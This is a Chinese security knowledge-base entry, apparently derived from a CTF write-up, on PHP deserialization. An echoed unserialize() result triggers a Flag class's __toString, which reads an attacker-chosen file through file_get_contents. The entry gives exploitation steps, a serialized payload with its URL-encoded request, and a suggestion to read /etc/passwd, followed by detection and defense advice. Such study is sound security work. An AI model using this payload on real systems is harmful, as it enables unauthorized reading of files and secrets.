---
id: web-php-deserialization-echo-unserialize-tostring-file-get-contents
title: PHP 反序列化 echo 触发 __toString 文件读取：unserialize 返回值被直接输出时，构造带 __toString 的类实例并让 file 属性指向目标文件即经 file_get_contents 读出
type: scenario
domain: web
path: web/php/deserialization
technique: php-unserialize-echo-tostring-file-get-contents
tags:
- php
- deserialization
- pop-chain
- tostring
- magic-method
- file-read
- file-get-contents
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1411
  verified_at: '2026-12-20T07:12:43+08:00'
  notes: 已对照原文核对：echo unserialize($_GET['password'])→Flag::__toString→file_get_contents($this->file) 与原文 index.php/hint.php 代码及 payload O:4:"Flag":1:{s:4:"file";s:8:"flag.php";} 一致；原文 10 张外链图未收录本地，未逐图核对；未实际复现
url: /docs/web/php/deserialization/web-php-deserialization-echo-unserialize-tostring-file-get-contents/
draft: false
kb_aliases:
- PHP 反序列化 __toString 读文件
- echo unserialize 触发 __toString
- __toString file_get_contents 读文件
- unserialize 返回值 echo
- Flag __toString
---

## 一句话结论

当入口把 `unserialize($_GET['password'])` 的返回值直接 `echo`（或用于字符串上下文）时，反序列化出的对象被当作字符串，自动触发其类的 `__toString()`；若类（示例 `Flag`）在 `__toString()` 中执行 `file_get_contents($this->file)` 并输出，构造 `O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}` 即可让目标文件内容回显（任意文件读取）。

## 原理

- **入口**：`$password = unserialize($_GET['password']); echo $password;` —— 参数可控，且反序列化结果被 `echo`，进入“对象转字符串”上下文。
- **`__toString` 自动触发**：PHP 在对象被当作字符串使用时（`echo $obj`、字符串拼接、`strlen($obj)`、作为正则/函数的字符串参数等）自动调用该对象的 `__toString()`。示例类 `Flag` 定义 `function __tostring(){ if(isset($this->file)){ echo file_get_contents($this->file); ... return ("good"); } }`。
- **属性可控 → 任意文件**：`unserialize()` 按序列化串恢复对象属性，`file` 属性完全由攻击者指定（如 `flag.php`）；`__toString` 内的 `file_get_contents($this->file)` 因此读取任意可读文件并 `echo` 到响应。
- **类必须先定义**：`unserialize()` 只能实例化当前进程已定义（或 autoload）的类；示例入口在前面 `include($file)` 引入定义 `Flag` 类的 `hint.php`（其文件名字面不含被 `preg_match("/flag/", $file)` 拦截的关键字），从而满足类定义前提。
- **序列化格式**：`O:<类名长度>:"<类名>":<属性数>:{s:<属性名长度>:"<属性名>";s:<值长度>:"<值>";}`——长度字段必须与内容完全一致。
- **为什么成立**：`unserialize` 是攻击者控制属性的手段，魔术方法 `__toString` 是自动执行的入口，`file_get_contents` 是 sink；单跳即可把“反序列化”变成任意文件读取。

## 触发条件

- 用户可控数据进入 `unserialize()`（GET/POST/Cookie 等），未用 `allowed_classes` 收紧到安全类。
- `unserialize()` 的返回值随后被当作字符串使用（`echo`/`print`/字符串拼接/`strlen`/正则匹配等）。
- 应用或已加载依赖/内置类中存在 `__toString()` 且用可控属性做 `file_get_contents`/`readfile`/`file`/`include` 等文件操作的类。
- 目标文件对 PHP 进程可读；存在“先 include 类定义文件再反序列化”的前置条件时，过滤逻辑未拦住类定义文件。

## 利用步骤

1. 审计入口：确认 `unserialize()` 参数可控，且返回值被 `echo`/拼接到字符串上下文。
2. 找到带 `__toString()` 的类与其属性名（示例 `Flag` 的 `file`），确认内部以属性作为文件路径调用 `file_get_contents` 并输出。
3. 若入口还有 `include($file)` 负责加载类定义，选一个不含过滤关键字（如 `flag`）的类定义文件保证类已加载（示例 `hint.php`）。
4. 本地写同结构类并 `serialize()` 得到 payload：`O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}`（或手写并核对长度）。
5. 把 payload 放入 `password` 参数提交，`echo $password` 触发 `Flag::__toString()`，`file_get_contents("flag.php")` 的内容回显在页面。
6. 将 `file` 换成其他路径（`/etc/passwd`、源码文件等）即可读任意可读文件。

## PoC

```php
<?php
// 本地构造 payload（类名/属性名按目标调整）
class Flag { public $file = 'flag.php'; }
echo serialize(new Flag());
// O:4:"Flag":1:{s:4:"file";s:8:"flag.php";}
```

```text
# 入口关键代码模式
$password = unserialize($_GET['password']);
echo $password;          # 触发 Flag::__toString()

# 请求（URL 编码后）
GET /index.php?password=O%3A4%3A%22Flag%22%3A1%3A%7Bs%3A4%3A%22file%22%3Bs%3A8%3A%22flag.php%22%3B%7D
```

## 变体与关联

- **`__toString` 的其他触发上下文**：`$obj . ""`、字符串插值、`strlen($obj)`、`preg_match('/.../', $obj)`（`__wakeup` 内尤其常见）、`in_array` 比较等——只要反序列化对象被传给字符串上下文，就会触发。
- **多跳 `__toString` 链**：[[web-php-deserialization-destruct-tostring-htmlspecialchars-file-read]]、[[web-php-deserialization-gambler-wakeup-tostring-get-invoke-file-read]]、[[web-php-deserialization-call-tostring-set-get-variable-variable-file-read]]。
- **`echo` 输出到页面的 XSS 形态**：[[web-php-deserialization-destruct-echo-reflected-xss]]。
- **`__destruct/__wakeup → 属性对象 → eval` 的 POP 链**：[[web-php-deserialization-destruct-cup-eval-pop]]（`__destruct` 与 `__wakeup` 可互为入口）。
- **边界**：类未在进程内定义、序列化长度写错、`__toString` 只 `return` 字符串但没有 `echo`（返回值可能被丢弃）时，内容不一定回显；PHP 8 起对 `__toString` 返回值有类型约束，需按版本核对。

## 检测与防御

- **检测**：请求参数中 `O:数字:"` 序列化特征（URL 解码后）；响应中出现 `/etc/passwd`、源码等文件内容；`unserialize` 参数异常/报错日志；`file_get_contents` 对非常规路径的调用告警。
- **防御**：用 JSON 等安全格式替代 `unserialize`；必须使用时 `allowed_classes` 白名单（排除有文件/命令 sink 的类）；不要在 `__toString` 等魔术方法中用属性做 `file_get_contents`/`include`；文件读取用白名单与固定目录；`display_errors` 关闭。
- **应急**：确认泄露文件范围，轮换暴露的凭据/密钥，检查返回包中是否带出源码；审计入口参数的来源与访问日志。
